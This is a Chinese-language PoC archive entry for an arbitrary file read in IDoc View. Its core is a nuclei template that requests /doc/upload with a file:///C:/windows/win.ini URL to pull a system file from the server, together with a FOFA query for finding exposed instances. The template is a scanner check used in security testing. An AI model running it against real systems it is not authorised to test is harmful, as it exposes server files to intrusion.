---
title: 'idocview-lfi: IDoc View - Arbitrary File Read'
cve: ''
severity: 高危
type: ''
vendor: ''
product: IDoc View
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/idoc/idocview-lfi.yaml
biupoc_url: https://poc.biu.life/ti/3tlVbpugZ-7v4cstYTVYRcd2oMB4x9ofPsR2HZ8jMMvzPEGP4a6CRXfRp7cihp8zOBfAMRDFd5PIN9tl5dlJKLd6zQ
references:
- https://s4e.io/tools/idoc-view-arbitrary-file-read
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/idoc/idocview-lfi.yaml
- https://www.scribd.com/document/750003702/nykaa
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://mygit.osfipin.com/release/148069935
---

# idocview-lfi: IDoc View - Arbitrary File Read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/3tlVbpugZ-7v4cstYTVYRcd2oMB4x9ofPsR2HZ8jMMvzPEGP4a6CRXfRp7cihp8zOBfAMRDFd5PIN9tl5dlJKLd6zQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：IDoc View
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: idocview-lfi

info:
  name: IDoc View - Arbitrary File Read
  author: DhiyaneshDK
  severity: high
  classification:
    cwe-id: CWE-22,CWE-73
  metadata:
    verified: true
    max-request: 1
    fofa-query: title=="在线文档预览 - I Doc View"
  tags: idoc,lfi,file-read,vuln

variables:
  file: "{{to_lower(rand_text_alpha(5))}}"

http:

  - method: GET
    path:
      - "{{BaseURL}}/doc/upload?token=testtoken&url=file:///C:/windows/win.ini&name={{file}}.txt"

    matchers:
      - type: dsl
        dsl:
          - status_code == 200
          - contains(content_type, 'application/json')
          - contains_all(body, "ext", "srcUrl", "success", "md5")
        condition: and

    extractors:
      - type: regex
        part: body
        internal: true
        name: filepath
        group: 1
        regex:
          - '"srcUrl":"\/([a-z/0-9_.]+)"'
# digest: 4b0a00483046022100bd5e0176947e0d20994b079647e23404fe59c1818a6ed2125be357473d0c9d5d022100f23f7240774661cc3a59fcd2662e959606cf1b2019c61b030ebc48eaafc88016:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_idocview-lfi-idoc-view-arbitrary-file-read.yaml`](../../pocs/2025/2025_idocview-lfi-idoc-view-arbitrary-file-read.yaml)


## 参考链接

- https://s4e.io/tools/idoc-view-arbitrary-file-read
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/idoc/idocview-lfi.yaml
- https://www.scribd.com/document/750003702/nykaa
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://mygit.osfipin.com/release/148069935
